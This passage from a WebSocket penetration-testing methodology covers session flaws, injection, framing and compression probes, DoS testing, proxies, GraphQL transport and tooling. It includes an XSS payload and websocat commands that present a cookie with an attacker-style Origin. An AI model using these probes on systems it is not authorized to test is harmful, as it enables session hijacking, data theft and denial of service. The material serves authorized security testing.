- **Logout elsewhere.** Does the socket die? In many stacks it does not, and the still-live socket can perform actions that mint a fresh session or change account data — converting a partial logout into no logout at all.
- **Password change and credential revocation.** Same test, higher stakes. OWASP's cheat sheet explicitly calls out handling session expiration for long-running connections; absence of any server-side revalidation over hours is the norm, not the exception.
- **Role and permission reduction.** An administrator demoted mid-session who keeps an open socket frequently keeps the administrator's message privileges until reconnect. Where the client cooperates with a demotion test, this is a high-quality finding.
- **Idle and absolute lifetimes.** Leave a test socket open and probe it periodically. Report the measured lifetime (or the absence of one at the test's agreed duration) rather than asserting "connections never expire" from a short observation.

### Gap 4: unauthenticated socket, authenticated messages — and the reverse

Some designs open the socket freely and authenticate via a first message. The testable questions invert: can action or subscription messages be sent *before* the authentication message? Is there a timeout for sending it (the GraphQL-over-WebSocket protocol's `4408` close code exists precisely because one was needed)? Can the authentication message be sent twice, the second time as a different user, re-binding the connection? Conversely, in cookie-handshake designs, is there any message that *downgrades* the connection — a "switch workspace/tenant" message that changes the effective identity without re-checking membership? Tenant-switch messages are a recurring source of cross-tenant access and deserve the same substitution battery as object IDs.

## Deep dive: session handling over sockets

Because the browser API cannot set headers, every socket system picks one of four credential placements. Each has a characteristic failure profile; identify the placement first, then run its profile.

### Cookies on the handshake

The default, and the CSWSH-exposed placement. Beyond CSWSH, test: whether the socket accepts session cookies scoped more broadly than the application intends (a cookie with `Domain=.example.com` set by any sibling application is presented to the socket too); whether cookie attributes (`Secure`, `HttpOnly`) match the HTTP side; and the lifetime issues in Gap 3 above. `HttpOnly` does not mitigate CSWSH — the browser attaches the cookie without script ever reading it — and reports should pre-empt that misconception when clients raise it.

### Tokens in the URL

`wss://app.example.com/feed?token=eyJ...` is common because it works from any client. It is also the leakiest placement:

- The full URL, token included, is written to server access logs, proxy and CDN logs, and error-tracking systems — places session cookies never appear. Ask where handshake logs go and who can read them; demonstrate with the test account's token and a log excerpt provided by the client, or state the exposure as architectural if logs are unavailable.
- The token lands in browser history for page-driven connections and in any analytics that capture URLs.
- Tokens in URLs are rarely single-use or short-lived, because the client must reconnect with the same URL after every network drop. Test replay: reuse the captured URL hours later, from a different IP, after logout.

A stronger pattern the tester will also meet — and should verify rather than assume — is the **single-use ticket**: an authenticated HTTP request mints a short-lived, single-use ticket that the handshake presents. Test ticket lifetime, single-use enforcement (present the same ticket twice), binding (is the ticket tied to the account, the endpoint, the IP?), and whether an unused ticket survives logout.

### Tokens in the subprotocol header

The client offers the token as a `Sec-WebSocket-Protocol` value (sometimes alongside a real protocol name, sometimes base64-wrapped), and the server selects it back. Test: whether the token is echoed into any log or error (servers that reject unknown subprotocols sometimes reflect the offered list); whether a *wrong* token in the subprotocol still connects under a fallback protocol; and whether the real protocol negotiation breaks when the token contains characters outside the header-token grammar — implementations that silently truncate or split on commas have shipped authentication confusion. Also note for the report that this placement is *not* automatically CSWSH-safe by magic: it is safe only because a cross-site page cannot know the token; if the same token is obtainable cross-origin by any other means, the protection collapses.

### First-message authentication

The socket opens unauthenticated and the client sends credentials as its first frame. Beyond the ordering tests in Gap 4, check: whether the pre-authentication socket can subscribe to anything (a common leak: public-looking channels that carry private data), whether failed authentication closes the connection or merely flags it (flagged-but-open connections that still process some message types are a recurring bypass), and whether credentials sent in the first message are logged by message-logging middleware that was safe when messages were assumed non-sensitive.

## Deep dive: message-level injection

A socket message is an HTTP request that lost its headers and its audit trail. Every injection class that applies to HTTP parameters applies to message fields, with three aggravating factors: socket handlers are often written by a different team (or the same team in a hurry) than the HTTP API; the payload reaches *other clients* by design in broadcast features, which is the ideal delivery mechanism for stored XSS; and message traffic is rarely logged, so neither the client's monitoring nor the tester's evidence comes free.

### XSS delivered over the socket

The canonical case is PortSwigger's first WebSocket lab: a live-chat feature where the browser client encodes `<` and `>` before sending, the server trusts what arrives, and an intercepted message edited in the proxy to carry `<img src=1 onerror='alert(1)'>` executes in the support agent's browser when the chat is viewed. Generalise it:

- **Every rendering consumer is a target surface.** The same message may render in the sender's UI, other users' UIs, an admin console, a moderation queue, a mobile app's webview, an email digest, and a push notification preview. A payload inert in one consumer may execute in another with a different sanitiser (or none). Test the consumers the engagement can reach and name the untested ones as residual risk.
- **Client-side filtering is not a control.** Any encoding, length limit, or content rule implemented only in the shipped client is bypassed by editing the message in a proxy or sending it from a raw client. Findings should be framed against the server's behaviour: "the server stores and broadcasts markup it received over the socket without encoding; the web client's pre-send encoding is the only barrier and is bypassable with a proxy."
- **Beware the reverse direction.** Server-to-client messages are usually trusted by the client. If any user-controlled value (a display name, a room title, a filename) is embedded in server messages that clients insert into the DOM with `innerHTML`-style sinks, the injection point is an HTTP profile field and the detonation is the socket — test profile and metadata fields with socket rendering in mind.

### Query and command injection

Socket handlers resolve message fields into database queries (chat history retrieval, search, presence lookups), directory lookups, template renders, and occasionally shell commands (media processing, thumbnailing, export jobs triggered by message). Apply the standard batteries for each sink type to message fields, watching the socket's own error channel for the response: many socket APIs return errors in-band as message types, giving the tester a cleaner oracle than blind HTTP injection — and occasionally leaking the full server error, query text included, in the error message. Record error verbosity as its own observation; stack traces and query fragments delivered over the socket are information disclosure with a direct line into further exploitation.

### Second-order and cross-service injection

Messages frequently fan out: a socket gateway validates lightly and forwards to internal services over HTTP, gRPC, or a message bus, where the payload is finally parsed. Payloads that are inert at the gateway may detonate at a consumer that assumes the gateway sanitised them — including log pipelines (log forging via newlines and control characters in message fields), analytics exports, and notification templating. The tester cannot usually see these consumers; the practical approach is to include a small set of marker payloads (unique strings, encoding probes) in the battery and ask the client to check downstream systems, recording the request and the outcome in the report either way.

### Binary and non-JSON messages

Not all sockets speak JSON. Protobuf, MessagePack, and raw binary protocols appear in gaming, telemetry, and trading. The methodology survives the encoding: map the grammar from client source or by differential fuzzing of captured messages, then apply the same authorization substitution and injection logic at the field level. Two binary-specific notes: length-prefixed fields invite integer and length mismatches (declare a longer field than supplied, truncate mid-field, observe parser behaviour — under approval, since parser crashes drop connections), and compressed-then-encrypted or otherwise transformed payloads must be attacked at the layer where the tester can produce valid messages, usually by instrumenting the legitimate client rather than hand-crafting bytes.

## Deep dive: TLS, `wss://`, and mixed content

RFC 6455 defines two schemes: `ws://` (default port 80, cleartext) and `wss://` (default port 443, WebSocket over TLS). Everything testable in this area follows from which scheme a given connection actually used.

- **`ws://` in production is a finding on its own.** A cleartext socket exposes message content and the handshake credential to every on-path observer, and — worse than passive reading — permits an on-path attacker to inject messages into an established channel in either direction. OWASP's cheat sheet is unambiguous: never use `ws://` in production. Test every discovered endpoint for a cleartext listener, including on the application's other hostnames and non-standard ports.
- **Mixed content is browser-mitigated, not solved.** A page served over HTTPS that attempts a `ws://` connection is blocked as mixed content by modern browsers. That fact closes the *browser page* downgrade path and no other: non-browser clients, older embedded webviews, and the application's own HTTP pages (if any survive) remain exposed, and a target that *listens* on `ws://` invites connection attempts from contexts the browser rule does not govern. Report the listening socket, and describe the browser mitigation accurately rather than claiming either full exploitability or full safety.
- **Certificate validation on `wss://`.** Browser clients inherit the browser's TLS validation. Non-browser clients — mobile apps, desktop agents, server-side socket consumers — implement their own, and the testable questions are the standard ones for the client under assessment: does it accept a self-signed or wrong-host certificate, does it pin, and what happens on validation failure? Use a test endpoint presenting a bad certificate and a client build the client provides; do not intercept production users' TLS.
- **Downgrade and redirect behaviour.** If the `wss://` handshake endpoint answers an HTTP request with a redirect, follow where it goes; a redirect from the secure endpoint to a `ws://` URL, or an application that falls back to `ws://` when `wss://` fails (a pattern in hand-rolled reconnect logic), hands an on-path attacker a downgrade lever. Test by making the secure endpoint unreachable from a test client and observing the fallback.
- **Localhost and private-network sockets.** A distinct, genuinely observed pattern: desktop agents and local services listen on `ws://127.0.0.1:<port>`, and arbitrary web pages attempt connections to them — the browser treats the socket as just another cross-origin connection, and if the local service performs no origin or token check, any site the user visits can drive the local service. Where an engagement includes a product with a local component, enumerate its loopback listeners and repeat the CSWSH battery against them from a foreign-origin page. This is one of the few places a `ws://` listener is the *design*, which makes the origin check the only control — and its absence the whole finding.

## Deep dive: masking and framing internals

Testers do not need to hand-craft frames often — proxies and libraries handle framing — but four internals from RFC 6455 §5 explain real findings and should be understood precisely.

### The frame

A frame is: one byte carrying FIN, three reserved bits (RSV1–RSV3), and a 4-bit opcode; one byte carrying the MASK bit and a 7-bit payload length; an extended length (16-bit if the 7-bit value is 126, 64-bit if 127); a 4-byte masking key if MASK is set; then the payload. Opcodes: `0x0` continuation, `0x1` text, `0x2` binary, `0x8` close, `0x9` ping, `0xA` pong; `0x3`–`0x7` and `0xB`–`0xF` are reserved. Control frames (close, ping, pong) must not be fragmented and carry at most 125 bytes. A message may be split across a first frame plus continuation frames, and control frames may be interleaved between fragments.

### Masking — what it is and is not

Every client-to-server frame **must** be masked: each payload byte is XORed with a fresh random 4-byte key (`byte[i] ^ key[i % 4]`). Server-to-client frames **must not** be masked. A server **must** fail a connection on receiving an unmasked client frame (protocol error, close code 1002), and a client must fail a connection on receiving a masked server frame.

Masking is **not encryption and not integrity protection** — the key travels in the frame itself, and anyone who can read the frame can unmask it. Its purpose, per RFC 6455 §10.3, is narrower and historical: during the protocol's design, researchers showed that attacker-controlled bytes on an upgraded connection could be shaped to look like HTTP responses and poison transparent proxy caches. Random masking makes the bytes a browser page causes to appear on the wire unpredictable to that page's script, breaking the cache-poisoning primitive. Two tester consequences follow. First, never describe masking as a confidentiality control in a report. Second, a server that *accepts unmasked client frames* is non-conformant in a way that matters mainly as a signal: the frame parser is hand-rolled or misconfigured, and its other edges (below) deserve attention.

### Framing edges an attacker probes

All of the following are parser-differential and robustness probes; run them with a raw socket client (the Python tooling below can be extended, or a dedicated frame-crafting script written for the engagement), and treat crashes as availability-relevant — agree before sending malformed frames to a shared production backend.

- **Reserved opcodes and RSV bits.** Send a frame with a reserved opcode, or with RSV2/RSV3 set and no extension negotiated. Conformant stacks fail the connection (1002); stacks that ignore or mishandle them reveal a parser that may also mishandle the cases below.
- **Invalid UTF-8 in text frames.** Text payloads must be valid UTF-8; invalid sequences must fail the connection (1007). Servers that pass invalid UTF-8 through to JSON parsers, databases, or other clients create encoding differentials — the value the authorization layer inspected is not the value the storage or rendering layer processes.
- **Length lies.** Declare a payload length larger than the data sent and hold the frame open; declare the 64-bit length form for a small payload (permitted only where the minimal-length encoding rule is unenforced — RFC 6455 requires the minimal number of bytes to represent the length); send a frame whose 64-bit length has the most significant bit set (explicitly forbidden by the RFC). Observe whether the server buffers unboundedly, truncates, or fails cleanly — results feed the availability section with real measurements instead of guesses.
- **Fragmentation games.** Fragment a message into many tiny continuation frames; interleave a second message's start before the first completes (illegal — a new data frame may not start until the fragmented message finishes); never send the final fragment. Servers must reassemble per connection and must not confuse fragments across connections; reassembly memory behaviour under slow fragment delivery is the slow-client DoS surface, approval-gated.
- **Control-frame abuse.** Ping with a full 125-byte payload, pings at high rate, a close frame with a one-byte payload (a close body is either empty or at least two bytes — a single byte is a protocol error), close frames carrying invalid status codes, or no close frame at all (TCP just vanishes). The interesting results are servers that allocate per ping, reflect ping payloads into logs or messages, or leak state when connections die without a close handshake — orphaned subscriptions and presence entries are functional bugs with security consequences (a "user" who appears online and addressable indefinitely).

### Close codes the tester will actually meet

RFC 6455 §7.4 registers the codes below. A server's choice of close code is diagnostic evidence: the right code at the right moment shows a stack that distinguishes protocol failure from policy refusal from overload, and a stack that closes everything with `1006`-style silence (TCP dropped, no close frame — `1006` is a reserved code a client *infers*, never one a peer may send) is telling you its error paths were never finished.

| Code | Meaning | Testing significance |
|---|---|---|
| 1000 | Normal closure | Expected at clean disconnect |
| 1001 | Going away | Server shutdown / page navigation |
| 1002 | Protocol error | The correct answer to unmasked client frames, reserved opcodes, malformed close bodies |
| 1003 | Unsupported data | Binary sent where only text is accepted, or vice versa |
| 1007 | Invalid payload data | The correct answer to invalid UTF-8 in a text frame |
| 1008 | Policy violation | The generic refusal — often used for authorization failures and origin rejections post-upgrade |
| 1009 | Message too big | Proof a message-size limit exists and where it sits |
| 1011 | Internal server error | A handler crashed on your input; record the exact message that caused it |
| 1012 / 1013 | Service restart / try again later | Backpressure and overload signals; relevant to availability tests |
| 4000–4999 | Application-defined | Where protocols like `graphql-ws` place their semantics (the 44xx codes in the transport-parity section) |

### Why this matters beyond conformance trivia

Intermediaries parse frames too. A proxy, gateway, or WAF that reassembles messages to inspect them, facing a server that streams frames without reassembly (or vice versa), creates the classic differential: the inspector and the endpoint disagree about where messages begin and end, and content placed in the disagreement reaches the application uninspected. Where the engagement architecture includes a frame-inspecting intermediary, differential probes — fragmented payloads, interleaved control frames, extension-negotiated messages the intermediary does not decode — are the highest-value framing tests, and their results should be reported as inspection bypasses with the exact frame sequence preserved as evidence.

## Deep dive: per-message compression (`permessage-deflate`)

RFC 7692 defines `permessage-deflate`: when negotiated in `Sec-WebSocket-Extensions`, each message's payload is compressed with raw DEFLATE before framing, and RSV1 marks a compressed message. Negotiation parameters include `server_no_context_takeover`, `client_no_context_takeover`, and window-size limits (`server_max_window_bits`, `client_max_window_bits`). "Context takeover" means the LZ77 sliding window persists across messages on the connection, so later messages can reference strings from earlier ones.

Testable surface, in order of how often it produces findings:

1. **Decompression without a decompressed-size cap.** DEFLATE's expansion ratio on crafted data is roughly 1000:1, so a small compressed message can inflate to gigabytes. Any peer that inflates without enforcing a maximum *decompressed* size — note that a maximum *frame* size does not help, since the bomb is small on the wire — is exposed to a decompression bomb (CWE-409, improper handling of highly compressed data). This is not theoretical: unbounded `permessage-deflate` inflation has produced real denial-of-service advisories in maintained WebSocket client libraries, in both directions (a malicious server bombing clients, and a malicious client bombing a server that auto-negotiates the extension). Testing is approval-gated: agree a ceiling, send one message whose decompressed size steps toward it, and measure memory behaviour with the client's cooperation. Report the cap's presence or absence and the measured behaviour at the agreed ceiling — never detonate an unbounded bomb against production to "prove" it.
2. **Compression negotiated where the application never intended it.** Servers that accept the extension from any client because the framework enables it by default expose the bomb surface and the CPU cost of inflating attacker data on every message. Record whether the legitimate client offers the extension; a server-side negotiation nobody uses is pure attack surface, and the defence note writes itself.
3. **CPU asymmetry at modest sizes.** Even below bomb scale, inflating is more expensive than the sender's cost of generating compressible data. Under the availability approval, a measured rate test (messages per second of highly compressible content versus ordinary content, watching server CPU) quantifies this honestly; without approval, note the negotiated parameters and move on.
4. **Context takeover and secret-adjacent data.** Where context takeover is enabled and a single connection mixes attacker-influenced data with secrets (tokens echoed in messages, per-user data on a shared server-side connection in gateway architectures), compression creates a theoretical oracle in the CRIME/BREACH family: guesses that match secret bytes compress measurably shorter. Label this honestly in reports — it requires a specific and uncommon architecture (shared compression context across trust boundaries), it is a low-bandwidth oracle even then, and it should be raised as a design observation with its preconditions spelled out, not claimed as a demonstrated breach unless the tester actually recovered bytes, which is rarely proportionate on a real engagement.
5. **Intermediary blindness.** A frame-inspecting proxy that does not implement RFC 7692 sees compressed bytes, not messages. If the security model assumes the intermediary inspects socket content, negotiated compression silently voids the assumption (see the framing differential discussion above). Check whether the intermediary strips the extension offer, decodes, or passes through — each answer is reportable.

## Deep dive: denial of service — the socket-specific classes, honestly labelled

WebSocket servers hold state per connection — memory, a file descriptor, subscription registrations, often a database presence row — and connections are designed to live for hours. That inverts HTTP's economics: the attacker spends little to make the server hold a lot, for a long time. The classes below are real, but this is also the section where testers most often over-claim, so each class carries its honest label. **All active tests in this section require the separate availability approval from the Authorization section. Without it, the deliverable is the passive evidence: configured limits as documented or observed, and the absence of visible limits stated as an observation, not a demonstrated outage.**

- **Connection exhaustion.** Open connections until the server refuses new ones, hits a file-descriptor or memory ceiling, or degrades. *Honest label:* meaningful only with a measured number ("the server accepted 4,800 concurrent connections from a single IP with no challenge and began refusing legitimate handshakes at ~5,000") obtained under approval with an agreed ceiling. "No rate limiting observed" from opening fifty connections is an observation, not exhaustion.
- **Slow clients and slow readers.** Connections that complete the handshake and then send fragments or messages extremely slowly, or that stop reading so server-side send buffers accumulate. Long-lived by design, sockets are unusually exposed to this Slowloris-family pattern. *Honest label:* test with a handful of slow connections and server-side observation from the client team where possible; the finding is usually "no idle/incomplete-message timeout," measurable without mass slow connections.
- **Unbounded subscriptions.** One connection subscribing to thousands of channels, or subscribing to high-volume feeds it never reads, multiplies server fan-out work per event. *Honest label:* subscription count per connection is directly countable by the tester on their own connection — report the count reached and any server response, up to the agreed ceiling.
- **Oversized messages and reassembly memory.** Single messages or fragmented sequences at and beyond documented limits. *Honest label:* report the largest accepted message size as measured; the decompression variant is covered above. A server enforcing `max_size` cleanly (close code 1009, "message too big") is a pass and should be recorded as one.
- **Ping and heartbeat games.** Connections that never answer pings should be culled by the server; if they are not, dead connections accumulate (a functional route to exhaustion). Conversely, high-rate client pings should not each trigger expensive work. Both are testable at small scale.
- **Handshake flooding.** The upgrade is an HTTP request and inherits HTTP flood economics, plus the server's cost of allocating connection state on success. This is usually a generic infrastructure question (does the edge rate-limit?) rather than a socket finding; raise it only where socket handshakes are demonstrably cheaper to make the server accept than ordinary requests are, or where they bypass a limit applied to the rest of the application.

The professional pattern for this whole section: agree ceilings, measure precisely, stop at the ceiling, and report numbers with their conditions. A client can act on "no per-IP connection limit found; 1,000 concurrent connections from one host accepted, test stopped at agreed ceiling" — they can act on nothing in "the WebSocket is vulnerable to DoS."

## Deep dive: WebSocket through proxies, CDNs, and caches

Production sockets rarely terminate at the application. A CDN edge, load balancer, or reverse proxy accepts the handshake and holds the connection, and each intermediary is a place where the socket path can quietly diverge from the HTTP path the security controls were built for.

- **Control bypass by path.** WAF rules, IP allowlists, authentication middleware, and rate limits are commonly configured per path or per listener for HTTP routes. The socket path — often a single long-lived route like `/socket`, `/ws`, `/cable`, `/signalr` — may sit outside those rule sets entirely, or on a separate listener that never received them. Test the controls that protect the nearest equivalent HTTP functionality and check each one against the socket route: does the IP allowlist apply, does the WAF see the handshake, does the edge rate-limit upgrades?
- **Header trust at the boundary.** If the proxy appends `X-Forwarded-For` and the application trusts it, a direct-to-origin connection (where reachable) or a proxy that preserves client-supplied values lets the tester spoof it — the handshake-manipulation pattern from Phase 2. Establish which hop sets the header and whether the application-facing value is the proxy's or the client's.
- **Timeouts and silent truncation.** Intermediaries impose idle timeouts (commonly 60–120 seconds at default settings) that kill quiet sockets; applications answer with heartbeat pings. The security-relevant questions are narrower: does any hop *buffer* or *transform* messages, does the CDN terminate and re-originate the socket (creating two handshakes whose security properties can differ — `Origin` checked at the edge, credentials checked at the origin, each assuming the other did both), and are handshake failures at the origin masked by edge retries in a way that hides brute-force or ticket-guessing attempts from logs?
- **Caching.** The handshake itself is a `GET`, and while a `101` response is not cacheable in any normal sense, the historical reason masking exists (RFC 6455 §10.3) is intermediary cache poisoning from upgraded connections, and the modern practical issue is adjacent: ticket-issuing endpoints, socket bootstrap/config endpoints, and the pages that embed socket tokens *are* cacheable HTTP responses. Check cache headers on any endpoint that mints socket credentials or returns per-user socket configuration; a shared cache serving one user's ticket or token to another is a credential-disclosure finding that happens to wear a socket costume.
- **Logging asymmetry.** Proxies log the handshake as one HTTP request and then nothing for hours of messages. Confirm what the client can actually see after an incident: handshake logs with source IP and account, connection-duration records, and any message-level audit the application itself keeps. Absence of message-layer audit trails for sensitive actions performed over the socket (administrative messages, financial operations) is a legitimate reporting point — actions that would be logged over HTTP are invisible over the socket.

## GraphQL over WebSocket: transport parity

GraphQL subscriptions ride WebSocket, and the socket adds a transport layer with its own authentication moment, its own protocol versions, and its own failure modes. This section covers only that transport layer. Everything about the GraphQL operations themselves — depth and complexity limits, introspection policy, resolver-level authorization, batching — belongs to the library's GraphQL skill, which covers subscription depth in particular; do not duplicate that testing here, and cross-reference its results when reporting, because a subscription finding is usually a transport fact and a GraphQL fact wearing one coat.

Two wire protocols exist, and identifying which one the target speaks is the first task, because they differ in message names and a mismatch produces misleading errors:

| Purpose | `graphql-transport-ws` (current, implemented by the `graphql-ws` library) | `subscriptions-transport-ws` (legacy, deprecated, formerly Apollo) |
|---|---|---|
| Negotiated subprotocol value | `graphql-transport-ws` | `graphql-ws` |
| Open the session | `connection_init` | `connection_init` |
| Session accepted | `connection_ack` | `connection_ack` |
| Start an operation | `subscribe` (carries an operation `id`) | `start` |
| Event delivered | `next` | `data` |
| Operation error | `error` | `error` / `connection_error` |
| Operation complete | `complete` | `complete` |
| Keepalive | `ping` / `pong`, either side may initiate | Server periodically sends `ka` |

Transport-specific tests:

1. **Where the credential rides.** Browsers cannot set handshake headers, so GraphQL-over-WebSocket authentication conventionally travels in the `connection_init` payload (`connectionParams` on the client). Establish exactly when the server validates it: at `connection_init`, lazily at first `subscribe`, or — the finding — per the HTTP API's token but never on the socket at all, with the socket trusting a connection the HTTP side would reject.
2. **Close-code behaviour.** The `graphql-ws` protocol reserves application close codes that double as a test oracle: `4401` (unauthorized — an operation attempted before `connection_init`, or a rejected context), `4403` (forbidden — the server refusing the `connection_init` credentials), `4408` (connection initialisation timeout — no `connection_init` arrived in time), `4409` (an operation `id` reused while still active), `4429` (too many initialisation requests). Probe each condition and record whether the server implements the protocol's refusals or silently accepts the offending behaviour — a server that accepts a second `connection_init`, re-binds identity mid-connection, or runs operations before initialisation has an authentication-state bug, whatever its GraphQL-layer controls look like.
3. **Parity of refusal.** Take operations the HTTP endpoint refuses for the test account (a mutation outside the account's role, a query against a restricted field) and issue them over the socket as `subscribe` payloads — both protocols permit queries and mutations over the socket, not only subscriptions, in many server configurations. Any operation accepted over the socket that is refused over HTTP is a transport parity finding.
4. **Legacy protocol fallback.** Offer the legacy subprotocol (`graphql-ws`) and legacy message names against a server that primarily speaks the current protocol. Servers running both stacks, or a compatibility shim, may apply the current stack's authentication hooks to one and not the other.
5. **Reconnection semantics.** Socket clients reconnect automatically and re-send `connection_init`. Test whether a token revoked between connections is refused on reconnect, and whether subscriptions silently resume after reconnect under a *different* account's token presented by the same client — a client-side confusion with server-side consequences where the server binds subscriptions to the connection rather than to the identity that created them.

Adjacent transports reward the same parity questions in miniature. **Socket.IO** is not raw WebSocket — it opens with an HTTP long-polling handshake (Engine.IO), exchanges a session id, and upgrades — so its handshake, its namespace-join messages, and its `auth` payload in the connect packet each need the origin, credential, and per-namespace authorization questions asked separately; its fallback polling path means "the socket" may be plain HTTP requests that other controls do see. **SignalR** similarly negotiates over HTTP (`/negotiate` returns a connection token) before choosing a transport. In both cases, map which security decision happens at which stage, and test the stages the development team most likely forgot: usually the negotiate/connect stage and the per-channel join.

## Worked example: one endpoint, end to end

The following compressed walkthrough shows the workflow applied to a single representative target — a support-chat socket at `wss://app.example.com/chat`, subprotocol `chat.v2`, cookie-authenticated. It is an illustration of method and evidence shape, not a claim about any real product.

**Phase 1 — mapping.** Driving the chat as a normal user produces one handshake in HTTP history (`GET /chat`, `101`, cookie `session=...`, no token parameter) and a message grammar of four client message types observed in WebSockets history:

```json
{"type":"ready"}
{"type":"send","body":"Hello, I need help with my order"}
{"type":"history","limit":20}
{"type":"typing","active":true}
```

The agent-side console is a separate page; its socket is the same endpoint, and its extra message types (`assign`, `close_ticket`, `internal_note`) are visible in the agent client's shipped JavaScript even though the user client never sends them. That asymmetry is noted for Phase 3.

**Phase 2 — handshake.** Stripping the cookie: handshake refused with `401` before upgrade — good. Substituting the second test account's cookie: connects as that account — expected. The browser CSWSH test: a page on a separate domain opens the socket while the tester is logged in as User A and sends `{"type":"ready"}` followed by `{"type":"history","limit":20}`. The collector receives User A's conversation history. The session cookie is `SameSite=Lax; Secure; HttpOnly` — yet the hijack succeeded, because the proof page was *also* exercised from a sibling subdomain variant during scoping and, decisively, because the target's mobile webview population and an embedded partner integration required `SameSite=None` on the production cookie actually observed in the handshake capture. The finding is written against the observed cookie, not the assumed one, and the origin matrix shows rows 1–6 of the bypass table all accepted: there is no origin check at all. **Finding 1: CSWSH, CWE-1385, demonstrated read of support history.**

**Phase 3 — authorization.** On User A's own legitimate connection, the tester sends the agent-only message types harvested from the agent client's code:

```json
{"type":"internal_note","ticket":1042,"body":"probe note from user account"}
{"type":"assign","ticket":1042,"agent":"user-a"}
```

Both are accepted; the internal note — a field agents use for notes customers must never see — is stored and later visible in the agent console, written by a customer account. `history` with another customer's ticket context returns that customer's transcript. **Finding 2: per-message authorization absent; the handshake's authentication is the only check, and agent-only operations and cross-customer reads are available to any connected customer.** This outranks Finding 1 in the report's remediation order, because it needs no victim interaction at all.

**Phase 4 — injection.** The `body` field of `send` is rendered in the agent console. The legitimate client encodes `<` before sending; editing the message in Burp's intercept to carry a markup payload stores it unencoded, and it renders as HTML in the agent console (verified in a test agent session, in the agreed test ticket queue, per the authorization rules). **Finding 3: stored XSS via socket message, client-side encoding the only barrier.**

**Phases 5–6.** No GraphQL surface exists; Phase 5 is recorded as not applicable with the discovery evidence. Availability approval was not granted for this engagement, so Phase 6 is passive only: the handshake negotiates `permessage-deflate` when offered by a raw client although the real client never offers it, and no message-size behaviour was actively probed. Both are reported as observations with a recommendation, explicitly marked *not actively demonstrated*.

**Phase 7 — evidence.** The report entry for each finding carries the handshake export, the message transcripts from both accounts, the CSWSH proof page source, and screenshots of server-side effects (the internal note in the agent console, the rendered payload in the test ticket). Retest, two weeks later: the origin fix passes rows 1–6 on `/chat` but the same matrix on a second endpoint discovered in retest scoping (`/notifications`) still accepts row 3 — reported as a partial fix with the endpoint named.

The walkthrough's lesson is the ordering: the classiest vulnerability (CSWSH) was *not* the most severe finding. The per-message authorization gap was found by reading the other client's code and replaying its grammar — the single highest-yield habit in socket testing.

## Tooling

> [!TIP]
> Tooling claims in this section are limited to tools and options verified against their documentation. Where an option differs between versions, the version note says so.

### Burp Suite (Proxy, Repeater)

The primary manual tool, per PortSwigger's own WebSocket testing documentation:

- **Proxy → WebSockets history** lists every socket connection made through the proxy, its handshake, and all messages in both directions. The handshake itself also appears in HTTP history, where its headers can be inspected like any request.
- **Intercept** can hold WebSocket messages in flight for editing before forwarding. Whether client-to-server and server-to-client messages are intercepted is configured in **Settings → Tools → Proxy → WebSocket interception rules** — enable the direction you need; leaving both on while driving a chatty application is unworkable, so intercept one direction at a time.
- **Send to Repeater** from any message in WebSockets history. In Repeater the tester edits and resends individual messages, sends new messages in either direction, and sees the connection's message history. The pencil icon next to the WebSocket URL opens the connection wizard: attach to an existing connected WebSocket, **clone** a connected WebSocket (a second live connection with the same handshake — the fastest route to testing whether one credential may hold parallel sessions), or **reconnect** a disconnected one — and when cloning or reconnecting, the handshake request can be edited before it is sent, which is the cleanest way to run the `Origin`, cookie, and header matrices of Phase 2.
- **Burp Collaborator** (Professional) serves as the collector for CSWSH proofs: the proof page posts exfiltrated socket data to the Collaborator payload URL, and interactions are polled in Burp.
- Note the edition boundary honestly in engagement planning: full WebSocket interception, editing, and Repeater support are Professional features; Community Edition's socket capability is limited, so confirm licensing before promising a workflow that depends on it.

### OWASP ZAP

ZAP provides a dedicated **WebSockets tab** listing connections and messages, supports breakpoints on socket messages (right-click a message → **Break…**, with payload-pattern and channel filters), and can send messages of a chosen type (text, binary, ping, pong, close) from its message editor — the ping/pong and close-type control is genuinely useful for the control-frame probes in the framing section, which Burp's message editor does not expose as directly. ZAP is the practical free alternative where Burp Professional is unavailable.

### websocat

`websocat` (by Vitaly Shukela) is a command-line WebSocket client and forwarder, "like netcat/curl/socat for `ws://`". Verified options from its `--help` (v1.14.x; run `websocat --help=long` for the full list, as many options are marked advanced):

```bash
# Simple interactive client: stdin/stdout to a socket (text mode)
websocat -t wss://app.example.com/chat

# Present a cookie and a chosen Origin on the handshake (CSWSH screening,
# header-trust probes, and raw-client Origin matrix work)
websocat -t \
  -H 'Cookie: session=9f2c1ab4e7d34001' \
  --origin https://attacker.example \
  wss://app.example.com/chat

# Send exactly one message and print the reply, then stop
printf '%s\n' '{"type":"history","limit":10}' | \
  websocat -t -1 wss://app.example.com/chat

# Accept a self-signed or otherwise invalid certificate (test rigs only)
websocat -t -k wss://staging.internal.example/socket

# Binary mode, and a listening socket forwarded to a local TCP service
websocat -b wss://app.example.com/telemetry
websocat ws-l:127.0.0.1:8080 tcp:127.0.0.1:5678
```

Flags used above, as documented: `-t`/`--text` sends text messages (default for stdio is binary-oriented line handling); `-b`/`--binary` sends binary messages; `-1`/`--one-message` sends and/or receives a single message; `-n`/`--no-close` suppresses the Close frame on EOF; `-k`/`--insecure` accepts invalid TLS certificates and hostnames; `-H`/`--header` adds a custom HTTP header to the client handshake request (repeatable); `--origin` adds an `Origin` header; `-v` increases verbosity. Simple server mode is `websocat -s 127.0.0.1:8080`. Remember the screening caveat: `websocat` is a non-browser client, so a handshake it completes with a foreign `--origin` is a lead for the browser CSWSH proof, never the proof itself.

### Python with the `websockets` library

For scripted probes — authorization replay across accounts, subscription enumeration, grammar fuzzing — the maintained `websockets` library (an implementation of RFC 6455 and RFC 7692) is the standard choice. In current versions (13+), the asyncio client is `websockets.asyncio.client.connect`, also exported as `websockets.connect`; handshake headers are passed with `additional_headers` (the older `extra_headers` name is deprecated), and `subprotocols=[...]` offers subprotocols. The following probe is complete and runnable; it connects with a cookie and a chosen `Origin`, optionally sends an authentication first message, then sends each payload from a file (one per line) and prints responses until a timeout, which is the skeleton of most scripted socket testing:

```python
#!/usr/bin/env python3
"""Minimal WebSocket probe for authorized testing.

Usage:
    python3 ws_probe.py wss://app.example.com/chat payloads.txt

Environment:
    WS_COOKIE   Cookie header value to present on the handshake.
    WS_ORIGIN   Origin header value to present (default: the app origin).
    WS_AUTH     Optional first message to send right after connecting.

Each line of the payload file is sent as one text message; responses are
printed as they arrive, with a short idle timeout ending the run.
"""

import asyncio
import os
import sys

import websockets


async def probe(url: str, payload_file: str) -> None:
    headers = {}
    cookie = os.environ.get("WS_COOKIE")
    if cookie:
        headers["Cookie"] = cookie
    origin = os.environ.get("WS_ORIGIN", "https://app.example.com")
    auth_message = os.environ.get("WS_AUTH")

